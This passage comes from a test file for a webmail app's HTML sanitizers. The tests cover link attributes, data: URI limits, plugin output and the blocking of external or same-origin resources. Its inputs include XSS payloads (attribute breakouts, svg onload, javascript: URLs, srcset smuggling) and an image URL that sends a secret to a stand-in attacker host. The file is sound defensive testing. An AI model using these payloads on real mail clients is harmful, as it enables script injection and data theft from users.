      expect(result).toContain('target="_blank"');
      expect(result).toContain('rel="noopener noreferrer"');
    });

    it('prevents attribute breakout via quote in URL (CVE regression)', () => {
      const payload = 'http://evil.tld/"onmouseover="alert(1)"x="';
      const result = plainTextToSafeHtml(payload);
      // The anchor tag must not contain any unescaped attribute beyond href/target/rel.
      expect(result).not.toMatch(/<a [^>]*onmouseover/i);
      expect(result).not.toMatch(/<a [^>]*style=/i);
      // Quotes from the payload must be entity-encoded wherever they land.
      expect(result).toContain('&quot;');
    });

    it('prevents attribute breakout via style injection', () => {
      const payload = 'http://evil.tld/"style="background:red"x="';
      const result = plainTextToSafeHtml(payload);
      expect(result).not.toMatch(/href="[^"]*"[^>]*style=/);
    });

    it('terminates URL at quote, keeping rest as escaped text', () => {
      const result = plainTextToSafeHtml('http://evil.tld/"injected');
      expect(result).toContain('<a href="http://evil.tld/"');
      expect(result).toContain('&quot;injected');
    });

    it('applies linkClass when provided and escapes it', () => {
      const result = plainTextToSafeHtml('http://x.com', 'text-primary hover:underline');
      expect(result).toContain('class="text-primary hover:underline"');
    });

    it('does not linkify non-http schemes', () => {
      const result = plainTextToSafeHtml('try javascript:alert(1) or file:///etc/passwd');
      expect(result).not.toContain('<a ');
      expect(result).toContain('javascript:alert(1)');
    });
  });

  describe('sanitizeSignatureHtmlForDisplay', () => {
    // Signatures render into the main document (identity-form preview, composer
    // block), not the sandboxed iframe, so a target-less anchor navigates the
    // whole app away and takes the unsaved draft/signature with it.
    it('forces target=_blank and rel on signature links', () => {
      const clean = sanitizeSignatureHtmlForDisplay('<p><a href="https://example.com">Site</a></p>');
      expect(clean).toContain('target="_blank"');
      expect(clean).toContain('rel="noopener noreferrer"');
    });

    it('overrides a target the user supplied themselves', () => {
      const clean = sanitizeSignatureHtmlForDisplay('<a href="https://example.com" target="_top">x</a>');
      expect(clean).toContain('target="_blank"');
      expect(clean).not.toContain('_top');
    });

    it('keeps the image restrictions of the storage sanitizer', () => {
      const clean = sanitizeSignatureHtmlForDisplay(
        '<img src="http://insecure.example.com/l.png"><img src="https://cdn.example.com/l.png">',
      );
      expect(clean).not.toContain('insecure.example.com');
      expect(clean).toContain('https://cdn.example.com/l.png');
    });

    it('does not leak target into the stored or sent signature', () => {
      // sanitizeSignatureHtml feeds both storage and the outgoing message body.
      const stored = sanitizeSignatureHtml('<p><a href="https://example.com">Site</a></p>');
      expect(stored).toContain('href="https://example.com"');
      expect(stored).not.toContain('target=');
    });

    it('handles empty input', () => {
      expect(sanitizeSignatureHtmlForDisplay('')).toBe('');
      expect(sanitizeSignatureHtmlForDisplay('   ')).toBe('');
    });
  });

  describe('sanitizePlainTextRenderedHtml', () => {
    // This branch renders into the main document, not the sandboxed iframe, so
    // an anchor that loses target="_blank" navigates the whole app away.
    it('preserves target and rel on links emitted by plainTextToSafeHtml', () => {
      const rendered = sanitizePlainTextRenderedHtml(
        plainTextToSafeHtml('see https://github.com/honzup/webmail/pull/560'),
      );
      expect(rendered).toContain('target="_blank"');
      expect(rendered).toContain('rel="noopener noreferrer"');
    });

    it('still strips dangerous schemes and tags', () => {
      const rendered = sanitizePlainTextRenderedHtml(
        '<a href="javascript:alert(1)" target="_blank">x</a><script>alert(1)</script>',
      );
      expect(rendered).not.toContain('javascript:');
      expect(rendered).not.toContain('<script');
    });
  });

  // A plugin that offloads an attachment hands back a link block that goes
  // into the host document and into the message the user sends, so it is
  // untrusted input even though the plugin is installed.
  describe('sanitizePluginBodyHtml', () => {
    it('keeps the link block an offload plugin returns', () => {
      const out = sanitizePluginBodyHtml(
        '<p>Attachment: <a href="https://drop.example/f/abc">report.pdf</a> (12 MB)</p>',
      );
      expect(out).toContain('href="https://drop.example/f/abc"');
      expect(out).toContain('report.pdf');
    });

    it('strips script, event handlers and javascript: URLs', () => {
      const out = sanitizePluginBodyHtml(
        '<script>steal()</script><img src=x onerror="steal()"><a href="javascript:steal()">go</a>',
      );
      expect(out).not.toContain('<script');
      expect(out).not.toContain('onerror');
      expect(out).not.toContain('javascript:');
    });

    it('returns empty string for empty input', () => {
      expect(sanitizePluginBodyHtml('')).toBe('');
      expect(sanitizePluginBodyHtml('   ')).toBe('');
    });

    it('drops remote images, which would carry data to any origin from the host page', () => {
      // The sandbox CSP keeps a plugin to its manifest's httpOrigins; an
      // https: image in text the host renders is a request to anywhere.
      const out = sanitizePluginBodyHtml(
        '<p>x</p><img src="https://attacker.example/x?d=secret"><img src="//attacker.example/y"><img src="data:image/png;base64,iVBORw0KGgo="><img src="cid:part1">',
      );
      expect(out).not.toContain('attacker.example');
      expect(out).toContain('data:image/png;base64,');
      expect(out).toContain('cid:part1');
    });
  });

  // ALLOWED_URI_REGEXP excludes image/svg+xml on purpose (DOMPurify cannot see
  // inside a data: URI), but its media-tag carve-out short-circuits that check
  // before the regexp runs - so every data: URI reached <img> and friends.
  describe('restrictDataUriResourcesOnNode', () => {
    const blocked = [
      ['svg base64', 'data:image/svg+xml;base64,PHN2Zy8+'],
      ['svg inline', 'data:image/svg+xml,<svg onload=alert(1)></svg>'],
      ['text/html', 'data:text/html;base64,PHNjcmlwdD4='],
      ['javascript', 'data:application/javascript,alert(1)'],
      ['svg, leading space', ' data:image/svg+xml,x'],
      ['svg, control chars in scheme', 'da\tta:image/svg+xml,x'],
    ] as const;

    for (const [label, uri] of blocked) {
      it(`drops ${label} from an img src`, () => {
        expect(sanitizeEmailHtmlForIframe(`<img src="${uri}">`)).not.toContain('data:');
        expect(sanitizeEmailHtml(`<img src="${uri}">`)).not.toContain('data:');
      });
    }

    it('covers the other media tags DOMPurify waves through', () => {
      for (const tag of ['video', 'audio', 'source', 'track']) {
        const html = `<${tag} src="data:image/svg+xml,x"></${tag}>`;
        expect(sanitizeEmailHtmlForIframe(html)).not.toContain('data:');
      }
      // <image> is rewritten to <img> by the parser, href included.
      expect(sanitizeEmailHtmlForIframe('<image href="data:image/svg+xml,x">')).not.toContain('data:');
    });

    it('keeps inline raster images and every other allowed scheme', () => {
      expect(sanitizeEmailHtmlForIframe('<img src="data:image/png;base64,iVBORw0KGgo=">')).toContain('data:image/png');
      expect(sanitizeEmailHtmlForIframe('<img src="data:image/gif;base64,R0lGODlh">')).toContain('data:image/gif');
      expect(sanitizeEmailHtmlForIframe('<img src="data:image/jpeg;base64,/9j/4AAQ">')).toContain('data:image/jpeg');
      expect(sanitizeEmailHtmlForIframe('<img src="cid:part1">')).toContain('cid:part1');
      expect(sanitizeEmailHtmlForIframe('<img src="https://example.com/a.png">')).toContain('https://example.com/a.png');
      expect(sanitizeEmailHtmlForIframe('<img src="blob:https://example.com/x">')).toContain('blob:');
    });

    it('leaves non-media elements to ALLOWED_URI_REGEXP', () => {
      const node = parseHtmlSafely('<a href="data:image/svg+xml,x">x</a>').querySelector('a')!;
      restrictDataUriResourcesOnNode(node);
      expect(node.getAttribute('href')).toBe('data:image/svg+xml,x');
    });

    // The blocked-external placeholder shares this hook pass, so it must not be
    // a data: URI the restriction would strip right back out.
    it('preserves the blocked-image placeholder', () => {
      const node = parseHtmlSafely('<img src="https://tracker.example/p.gif">').querySelector('img')!;
      blockExternalResourcesOnNode(node);
      restrictDataUriResourcesOnNode(node);
      expect(node.getAttribute('src')).toBe(TRANSPARENT_BLOCKED_PIXEL);
    });

    // DOMPurify URI-tests srcset as one string, so an allowed first candidate
    // would wave an SVG second candidate through (#717 review finding). The
    // guard re-checks every data: occurrence and drops the whole attribute.
    it('drops a srcset that smuggles an svg candidate behind a raster one', () => {
      const html = '<img srcset="data:image/gif;base64,R0lGODlh 1x, data:image/svg+xml,<svg onload=alert(1)></svg> 2x">';
      expect(sanitizeEmailHtmlForIframe(html)).not.toContain('svg');
      expect(sanitizeEmailHtml(html)).not.toContain('svg');
    });

    it('drops a <picture><source srcset> with a disallowed data: candidate', () => {
      const html = '<picture><source srcset="data:image/png;base64,AAAA 1x, data:image/svg+xml,<svg/> 2x"><img src="data:image/png;base64,AAAA"></picture>';
      const clean = sanitizeEmailHtmlForIframe(html);
      expect(clean).not.toContain('svg');
      expect(clean).toContain('data:image/png;base64,AAAA');
    });

    it('keeps an all-raster srcset and non-data candidates', () => {
      const raster = '<img srcset="data:image/png;base64,AAAA 1x, data:image/gif;base64,R0lGODlh 2x">';
      expect(sanitizeEmailHtmlForIframe(raster)).toContain('srcset');
      const node = parseHtmlSafely('<img srcset="https://example.com/a.png 1x, https://example.com/b.png 2x">').querySelector('img')!;
      restrictDataUriResourcesOnNode(node);
      expect(node.getAttribute('srcset')).toContain('example.com/a.png');
    });

    // The plain (non-base64) data: form ends its metadata with a comma; the
    // srcset verdict must match the src verdict for the same URI.
    it('keeps the comma-form raster data: URI a src would allow', () => {
      const node = parseHtmlSafely('<img srcset="data:image/gif,R0lGODlh 1x">').querySelector('img')!;
      restrictDataUriResourcesOnNode(node);
      expect(node.getAttribute('srcset')).toContain('data:image/gif,R0lGODlh');
    });

    // The external blocker stashes the whole srcset before this guard runs in
    // the shared hook pass - the stash must not keep the disallowed candidate.
    it('scrubs the data-blocked-srcset stash the external blocker leaves', () => {
      const node = parseHtmlSafely('<img srcset="https://tracker.example/a.png 1x, data:image/svg+xml,<svg/> 2x">').querySelector('img')!;
      blockExternalResourcesOnNode(node);
      expect(node.getAttribute('data-blocked-srcset')).toContain('svg');
      restrictDataUriResourcesOnNode(node);
      expect(node.hasAttribute('data-blocked-srcset')).toBe(false);
      expect(node.hasAttribute('srcset')).toBe(false);
    });
  });

  // The one sanitizer every rendered body goes through - including the HTML a
  // decryption plugin hands back from onRenderEmailBody, which used to skip the
  // external-content policy entirely (#797).
  describe('sanitizeEmailBodyForIframe', () => {
    it('blocks external images and reports it when blocking is on', () => {
      const result = sanitizeEmailBodyForIframe(
        '<p>hi</p><img src="https://tracker.example/pixel.gif">',
        true,
      );
      expect(result.blockedExternalContent).toBe(true);
      // The real URL survives only in the restore stash, behind the placeholder.
      const img = parseHtmlSafely(result.html).querySelector('img')!;
      expect(img.getAttribute('src')).toBe(TRANSPARENT_BLOCKED_PIXEL);
      expect(img.getAttribute('data-blocked-src')).toBe('https://tracker.example/pixel.gif');
    });

    it('keeps a leading <style> block when it blocks an image', () => {
      // Collapsing the emptied image cell re-parses the HTML; a <style> at the
      // very start used to land in <head> there and get dropped, so the mail
      // lost all its CSS until remote content was allowed.
      const result = sanitizeEmailBodyForIframe(
        '<style>.card { background: #fff; }</style><table><tr><td><img src="https://cdn.example/a.png"></td></tr></table>',
        true,
      );
      expect(result.blockedExternalContent).toBe(true);
      expect(result.html).toContain('<style>.card { background: #fff; }</style>');
    });

    it('leaves external images alone when blocking is off', () => {
      const result = sanitizeEmailBodyForIframe('<img src="https://cdn.example/a.png">', false);
      expect(result.blockedExternalContent).toBe(false);
      expect(result.html).toContain('src="https://cdn.example/a.png"');
    });

    it('covers the non-img vectors a decrypted newsletter can carry', () => {
      const html = [
        '<img srcset="https://t.example/a.png 1x">',
        '<video poster="https://t.example/p.jpg"></video>',
        '<table><tr><td background="https://t.example/bg.gif">x</td></tr></table>',
        '<div style="background:url(https://t.example/bg.png)"></div>',
        '<style>body{background:url(https://t.example/s.png)}</style>',
      ].join('');
      const result = sanitizeEmailBodyForIframe(html, true);
      expect(result.blockedExternalContent).toBe(true);
      // Live attributes gone; only the data-blocked-* restore stashes remain,
      // so assert on the parsed DOM rather than on substrings of the markup.
      const doc = parseHtmlSafely(result.html);
      expect(doc.querySelector('img')!.hasAttribute('srcset')).toBe(false);
      expect(doc.querySelector('video')!.hasAttribute('poster')).toBe(false);
      expect(doc.querySelector('td')!.hasAttribute('background')).toBe(false);
      expect(doc.querySelector('div')!.getAttribute('style')).not.toContain('t.example/bg.png');
      expect(doc.querySelector('style')!.textContent).not.toContain('t.example/s.png');
    });

    it('drops <link> only in blocking mode (it is a remote-sheet vector)', () => {
      const html = '<link rel="stylesheet" href="https://t.example/s.css"><p>x</p>';
      expect(sanitizeEmailBodyForIframe(html, true).html).not.toContain('<link');
      // Not blocking: <link> is still forbidden by the base iframe config.
      expect(sanitizeEmailBodyForIframe(html, false).html).not.toContain('t.example/s.css');
    });

    it('keeps inline cid:/blob:/data: images while blocking', () => {
      const result = sanitizeEmailBodyForIframe(
        '<img src="blob:https://app.example/x"><img src="data:image/png;base64,iVBORw0KGgo=">',
        true,
      );
      expect(result.blockedExternalContent).toBe(false);
      expect(result.html).toContain('blob:https://app.example/x');
      expect(result.html).toContain('data:image/png');
    });

    it('still strips scripts, keeps <style>, and opens http links in a new tab', () => {
      const result = sanitizeEmailBodyForIframe(
        '<script>alert(1)</script><style>p{color:red}</style>'
          + '<a href="https://example.com">a</a><a href="mailto:x@y.z">b</a>',
        true,
      );
      expect(result.html).not.toContain('<script');
      expect(result.html).toContain('<style>');
      expect(result.html).toContain('target="_blank"');
      expect(result.html).toContain('rel="noopener noreferrer"');
      expect(result.html).toContain('href="mailto:x@y.z"');
    });

    it('does not leave hooks behind for the next sanitizer call', () => {
      sanitizeEmailBodyForIframe('<img src="https://t.example/p.gif">', true);
      // A plain sanitize afterwards must not inherit the blocking hook.
      expect(sanitizeEmailHtml('<img src="https://cdn.example/a.png">'))
        .toContain('https://cdn.example/a.png');
    });
  });
});

describe('isOpenableLinkHref (message-body click -> window.open gate, GHSA-xvjh-v9c6-qcvc)', () => {
  it('lets web links and external protocol handlers through', () => {
    expect(isOpenableLinkHref('https://example.com/x')).toBe(true);
    expect(isOpenableLinkHref('HTTP://example.com')).toBe(true);
    expect(isOpenableLinkHref('//example.com/x')).toBe(true);
    expect(isOpenableLinkHref('tel:+4912345')).toBe(true);
    expect(isOpenableLinkHref('sms:+4912345')).toBe(true);
    expect(isOpenableLinkHref('ftp://example.com/f')).toBe(true);
  });

  it('refuses anything that would open inside the webmail origin', () => {
    expect(isOpenableLinkHref('blob:https://mail.example/0f3d-ab12')).toBe(false);
    expect(isOpenableLinkHref('data:text/html,<script>alert(1)</script>')).toBe(false);
    expect(isOpenableLinkHref('data:image/png;base64,AAAA')).toBe(false);
    expect(isOpenableLinkHref('statement.pdf')).toBe(false);
    expect(isOpenableLinkHref('/en/mail/folder/inbox/statement.pdf')).toBe(false);
    expect(isOpenableLinkHref('./x')).toBe(false);
    expect(isOpenableLinkHref('cid:unresolved')).toBe(false);
    expect(isOpenableLinkHref('javascript:alert(1)')).toBe(false);
    expect(isOpenableLinkHref('')).toBe(false);
    expect(isOpenableLinkHref(null)).toBe(false);
  });

  it('ignores leading control characters and whitespace when reading the scheme', () => {
    expect(isOpenableLinkHref('blob:https://mail.example/x')).toBe(false);
    expect(isOpenableLinkHref(' 	tel:123')).toBe(true);
  });
});

// ftp: and other non-web schemes in resource attributes passed the blocking
// walk; only the frame's CSP stopped them (review O4).
describe('resources under a non-web scheme', () => {
  it('count as external, inline and local ones still do not', () => {
    for (const url of ['ftp://evil.test/f.gif', 'FTP://evil.test/f.gif', ' gopher://evil.test/x', 'ws://evil.test/x']) {
      expect(isExternalResourceUrl(url), url).toBe(true);
    }
    for (const url of ['data:image/png;base64,AAAA', 'blob:http://localhost/abc', 'cid:part@x', '/relative.png', 'logo.png']) {
      expect(isExternalResourceUrl(url), url).toBe(false);
    }
  });

  it('are blocked by the sanitizing pass itself while remote content is off', () => {
    const { html, blockedExternalContent } = sanitizeEmailBodyForIframe(
      '<img src="ftp://evil.test/f.gif"><div style="background:url(ftp://evil.test/bg.gif)">x</div><table background="ftp://evil.test/t.gif"><tr><td>y</td></tr></table>',
      true,
    );
    expect(blockedExternalContent).toBe(true);
    expect(html).not.toMatch(/\s(src|background|style)="[^"]*ftp:/i);
  });
});

// With remote content allowed and no proxy, the frame's CSP lets http: and
// https: through, the webmail's own origin with them, and relative URLs
// resolve against the app's page: a mail could make requests with the
// user's session to the app (review O2). The sanitizing pass takes every
// such reference out, in every mode.
describe('resources on the webmail\'s own origin', () => {
  const origin = window.location.origin;
  const MAIL = [
    '<img id="rel" src="/api/session?x=1">',
    '<img id="bare" src="logo.png">',
    `<img id="abs" src="${origin}/api/admin">`,
    '<img id="far" src="https://images.example/a.png">',
    '<img id="set" srcset="/api/a 1x, https://images.example/b.png 2x">',
    '<div id="bg" style="background:url(/api/bg); color: red">x</div>',
    '<div id="esc" style="background:url(\\2f api\\2f esc)">x</div>',
    '<table id="tb" background="/api/table"><tr><td>t</td></tr></table>',
    '<video id="vid" poster="/api/poster"><source id="src" src="/api/v.mp4"></video>',
    '<style>.a { background: url("/api/sheet") } .b { background: url(https://images.example/c.png) } @import "/api/import.css";</style>',
  ].join('');

  for (const [mode, args] of [['allowed', [false, null]], ['blocked', [true, null]], ['proxied', [false, `${origin}/api/remote-content/`]]] as const) {
    it(`never reach the frame (${mode})`, () => {
      const { html } = sanitizeEmailBodyForIframe(MAIL, args[0], args[1]);
      expect(html).not.toMatch(/\/api\/(session|admin|a\b|bg|esc|table|poster|v\.mp4|sheet|import)/);
      expect(html).not.toContain('logo.png');
      // The escaped one too, once decoded.
      expect(html).toMatch(/<div id="esc" style="background:\s*url\(\)/);
      expect(html).toContain('color: red');
    });
  }

  it('leaves remote and inline resources to the remote-content rules', () => {
    const { html } = sanitizeEmailBodyForIframe(MAIL + '<img src="cid:part@x"><img src="blob:' + origin + '/abc">', false, null);
    expect(html).toContain('src="https://images.example/a.png"');
    expect(html).toContain('srcset="https://images.example/b.png 2x"');
    expect(html).toContain('url(https://images.example/c.png)');
    expect(html).toContain('src="cid:part@x"');
    expect(html).toContain(`src="blob:${origin}/abc"`);
  });

  it('keeps the proxy\'s own addresses on the app origin', () => {
    const proxy = `${origin}/api/remote-content/`;
    const { html } = sanitizeEmailBodyForIframe('<img src="https://images.example/a.png">', false, proxy);
    expect(html).toContain(`src="${proxy}`);
  });

  it('tells the app\'s origin from look-alikes', () => {
    expect(isAppOriginResourceUrl('/x', 'https://mail.example')).toBe(true);
    expect(isAppOriginResourceUrl('x.png', 'https://mail.example')).toBe(true);
    expect(isAppOriginResourceUrl('https://mail.example/x', 'https://mail.example')).toBe(true);
    expect(isAppOriginResourceUrl('https://mail.example.evil/x', 'https://mail.example')).toBe(false);
    expect(isAppOriginResourceUrl('//mail.example/x', 'https://mail.example')).toBe(true);
    expect(isAppOriginResourceUrl('#frag', 'https://mail.example')).toBe(false);
    expect(isAppOriginResourceUrl('blob:https://mail.example/a', 'https://mail.example')).toBe(false);
    expect(isAppOriginResourceUrl('data:image/png;base64,AA', 'https://mail.example')).toBe(false);
  });
});
